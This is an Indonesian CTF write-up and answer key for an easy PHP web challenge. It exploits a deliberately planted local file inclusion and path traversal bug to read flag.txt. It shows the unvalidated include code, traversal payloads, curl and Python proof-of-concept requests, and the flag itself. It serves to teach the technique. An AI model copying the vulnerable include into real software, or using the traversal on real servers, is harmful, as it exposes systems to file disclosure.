# Asset Leak — writeup

**Kategori:** web
**Tingkat kesulitan:** easy (100)
**Teknologi:** PHP 8 + Apache
**Vuln:** Local File Inclusion (LFI) / Path Traversal

---

## Intended solve path

1. Buka halaman utama → portal berita "Vanguard Insights".
2. Perhatikan URL memakai `index.php?page=<file>`.
3. Ganti nilai `page` agar keluar dari folder `views/` dan membaca
   `flag.txt` di webroot.
4. Flag tampil langsung di halaman.

Solve: `index.php?page=../flag.txt`

---

## Langkah 1 — Recon

Halaman utama (`/`) adalah portal berita dengan dua menu: **Ringkasan Pasar** dan
**Publikasi Riset**. Semua navigasi lewat satu parameter query:

```
index.php?page=market.php
index.php?page=reports.php
```

Komentar di dalam source halaman utama (`CTRL+U`) langsung menjelaskan
mekanismenya:

```html
<!--
    dev-note (rizky):
    setiap halaman portal adalah berkas php di folder views/ dan dipanggil
    lewat parameter `page`. karena cuma ditaruh dalam satu folder, kalau mau
    naik satu direktori tinggal pakai `../` di parameter `page`-nya. ...
-->
```

Jadi: `page` = nama file di folder `views/`, dan server menjalankan
`include __DIR__ . '/views/' . $page`.

## Langkah 2 — Deteksi LFI

Uji apakah `page` benar-benar diteruskan ke include server. Minta berkas yang
jelas tidak ada:

```
index.php?page=hack.php
```

Jika server menampilkan warning/kesalahan file tidak ditemukan (atau halaman
kosong), berarti nilainya langsung dipakai sebagai path. Di `src/index.php`:

```php
$page = $_GET['page'] ?? 'market.php';
include __DIR__ . '/views/' . $page;
```

Nilai `page` tidak divalidasi sama sekali → LFI.

## Langkah 3 — Path traversal ke flag.txt

Struktur direktori di dalam container:

```
/var/www/html/
 ├─ index.php
 ├─ flag.txt          <- target
 ├─ publications/
 │   ├─ q1_review.md
 │   └─ ...
 └─ views/
     ├─ market.php
     ├─ reports.php
     └─ read.php      <- lokasi include: /var/www/html/views/
```

`index.php` me-include dari `/var/www/html/views/`. Karena flag ada di
`/var/www/html/flag.txt`, cukup naik satu direktori dengan `../`:

```
index.php?page=../flag.txt
```

Yang dieksekusi server:

```php
include '/var/www/html/views/../flag.txt';   // = /var/www/html/flag.txt
```

Isi flag dirender ke dalam halaman → flag tampil.

## Jalur alternatif (bukan jalur utama)

Halaman pembaca artikel (`index.php?page=read.php&edition=q1_review.md`) juga
memakai parameter `edition` yang diteruskan mentah ke `file_get_contents()`:
`index.php?page=read.php&edition=../flag.txt` juga menghasilkan flag. Tapi
jalur utama yang paling simpel dan langsung adalah lewat `page`.

## PoC

### cURL

```bash
curl 'http://HOST:1309/index.php?page=../flag.txt'
```

Grep hasilnya:

```bash
curl -s 'http://HOST:1309/index.php?page=../flag.txt' | grep -o 'LKS{[^}]*}'
```

### Python (requests)

```python
import requests

BASE = 'http://HOST:1309'

r = requests.get(BASE + '/index.php', params={'page': '../flag.txt'})

print(r.text[r.text.find('LKS{'):r.text.find('}') + 1])
```

---

## Flag

```
LKS{ff17346e72542aacb56abb4307e423b5cfc16c0feefadc338df83952ebfa3a30}
```

## Catatan untuk penjaga soal

- `flag.txt` sengaja diletakkan di webroot (`/var/www/html/flag.txt`) dan
  **diblokir dari akses HTTP langsung** lewat `.htaccess`
  (`Require all denied`). Artinya peserta tidak bisa cukup membuka
  `/flag.txt` di browser — mereka harus lewat LFI pada parameter `page`.
- `src/.htaccess` ikut ter-copy ke `/var/www/html/.htaccess` — pastikan
  tidak menghapusnya saat rebuild, karena itulah yang menutup short-cut
  akses langsung.
- Hint di `challenge.yml` mengarahkan ke `flag.txt` satu direktori di atas
  `views/` agar solusi tidak guessy untuk level easy.
- `dist/` dibiarkan kosong (`files: null`) karena tidak ada berkas yang
  perlu dibagikan — seluruh solusi ada di layanan yang di-deploy.